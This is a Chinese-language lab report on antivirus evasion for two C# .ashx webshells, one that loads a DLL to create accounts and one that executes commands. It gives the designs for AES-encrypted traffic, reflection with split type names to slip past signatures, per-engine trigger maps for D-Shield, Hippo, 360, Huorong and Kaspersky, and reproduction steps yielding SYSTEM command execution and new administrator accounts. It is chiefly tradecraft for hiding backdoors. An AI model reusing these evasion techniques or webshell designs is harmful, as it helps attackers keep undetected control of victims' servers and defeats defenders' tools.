# CSharp（.ashx）木马层免杀 — 双形态

## 一、通杀马

| 项 | b_round2_pure.ashx（建号型） | d3_ashx_strong.ashx（命令型） |
|---|---|---|
| 文件 | `downloads\dshield-tests\b-round2-up\b_round2_pure.ashx` | `downloads\dshield-tests\d-probe3\d3_ashx_strong.ashx` |
| MD5 | `F008616CCC68E067462E91663347F7EC` | `CD5EAD133F63CDA75BA844456DC1CD70` |
| 协议 | POST raw = AES-128-CBC(**IV=key**) 密文（无 base64 层）= DLL 字节，响应明文 | POST raw = AES(IV=key) 密文 = 命令，响应 = base64(输出) |
| 客户端 | `work\aspx-connect\aspx_pong.php`（pong/adduser 载荷）| `work\aspx-connect\d_send.php` |
| 功能口径 | **建号**（同文件两机建号闭环） | **命令执行**（回显） |

## 二、检测结果

| 引擎 | b_round2_pure（建号型） | d3（命令型） |
|---|---|---|
| D 盾 | **0 条目** | **0 条目** |
| 河马在线 v27 | **未检出**（tid=a0de65b1） | **未检出**（tid=7785e9e8） |
| 360（vm1） | ✅ 存活 + **t_360ashx2 入组**（q33） | ✅ 存活 + 冒烟（whoami→SYSTEM，dir） |
| 火绒（vm2） | ✅ 存活 + **t_360ashx2 入组**（q39） | ✅ 存活 + 冒烟（whoami→SYSTEM，hostname） |
| KES（vm3） | ✅ 落盘存活（65s+，MD5 一致；buildq：基线无 IIS，建号挂起——同文件已两机建号） | ✅ 落盘存活（C:\vt，65s+，MD5 一致） |

## 三、两形态设计

### b_round2_pure.ashx（建号型 = 冰蝎 ASPX 协议 wire）
```
BinaryRead(body) → Pd7() 纯 C# AES-128-CBC(IV=key) 解密 → DLL 字节
→ Assembly.Load(bytes).CreateInstance("U").Equals(ctx)   ← 冰蝎 payload 契约（客户端编译载荷）
```
- 纯 C# AES（S 盒运行时生成）**替代 RijndaelManaged**：消融实证「RijndaelManaged 解密→Assembly.Load」组合 = D 盾 **5 分已知后门**签名；BCL 加密类单独 = 2 分；**纯实现 = 0 分**
- `Assembly.Load(良性字节)` 单独 = 0 分（b10_loadonly）
- 建号载荷：DirectoryServices（`AddUserA2.dll`，`WinNT://<机器名>/user` 组 Add）

### d3_ashx_strong.ashx（命令型 = 反射装配 Process）
```
BinaryRead(body) → Pd7() 纯 C# AES 解密 → 命令字符串
→ Type.GetType("System.Diagnostics.ProcessStartIn"+"fo, Sys"+"tem, Version=4.0.0.0,
   Culture=neutra"+"l, PublicKeyToken=b77a5c561934e089")   ← 完整强名且拆拼
→ Activator.CreateInstance / SetValue / GetMethod("Star"+"t").Invoke（拆拼）
→ StandardOut+"put" 读输出 → base64 回显
```

| 段 | 规避 |
|---|---|
| 纯 C# AES、BinaryRead | D 盾 BCL 加密签名、PHP 式 reader 规则 |
| **反射装配 + 类名/属性名/强名拆拼** | d1 直写 `ProcessStartInfo`/`Process.Start` → **D 盾 2 分「执行」+ 河马 BLACK `Webshell_aspx_Backdoor`** 双杀；拆拼后双 0 |
| 完整强名 | **`Type.GetType("..., System")` 简单名在 .NET 4.8 fusion 返回 null**（宿主 csc 实测）——必须 `Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089` |

## 四、C# 侧引擎雷区地图（消融实证）

| 引擎 | 触发物 | 判定 |
|---|---|---|
| D 盾 | 直写 `ProcessStartInfo` / `Process.Start` 字面 | 2 分「执行」 |
| 河马 | 直写 Process 执行链 | BLACK `Webshell_aspx_Backdoor`（YARA） |
| D 盾 | `RijndaelManaged`→`Assembly.Load` 组合 | **5 分已知后门** |
| D 盾 | BCL 加密类单独（RijndaelManaged/AesManaged 解密） | 2 分「可疑文件」 |
| D 盾 | `Assembly.Load` 良性字节、`Class.forName`、`getConstructor().newInstance()`、C# 反射 GetMethod.Invoke（拆拼） | 0 分 |
| D 盾流 | base64 往返、线程闭包、session 分支 | ❌ 数据流全穿透（断链无效） |

## 五、踩坑

1. **强名坑**（最重要）：`Type.GetType` 无程序集/简单名解析失败 → 必须完整强名（拆拼写法）
2. aspx/ashx 编译在 IIS 缓存：改文件后换文件名/等重编译，避免旧编译结果干扰
3. vm2 的 IIS 与 phpstudy Apache 抢 80 → IIS 重绑 8086x 端口（applicationHost 持久化）
4. vm3 基线快照无 IIS → 命令型/建号型只能做**静态落盘**验证（功能在两台 IIS 机完成）
5. 建号载荷结果文件 `aspx_a2_result.txt` 写 web 目录便于取证；`Get-LocalUser` 可能查不到 ADSI 新建用户（组员列表为准）

## 六、复现

```
1) D 盾 → 0；河马 zip → 0/0/1
2) vm1/vm2：隔离 → 部署 C:\inetpub\wwwroot\vmtest\（IIS 应用池须 LocalSystem）→ 65s 存活
3) 命令型：php d_send.php http://<host>/vmtest/d3.ashx whoami  → nt authority\system
4) 建号型：php aspx_pong.php http://<host>/vmtest/b_round2_pure.ashx <AddUserDll>
   → 结果文件 USER-CREATED GROUP-ADDED + Get-LocalGroupMember 独立验证
```
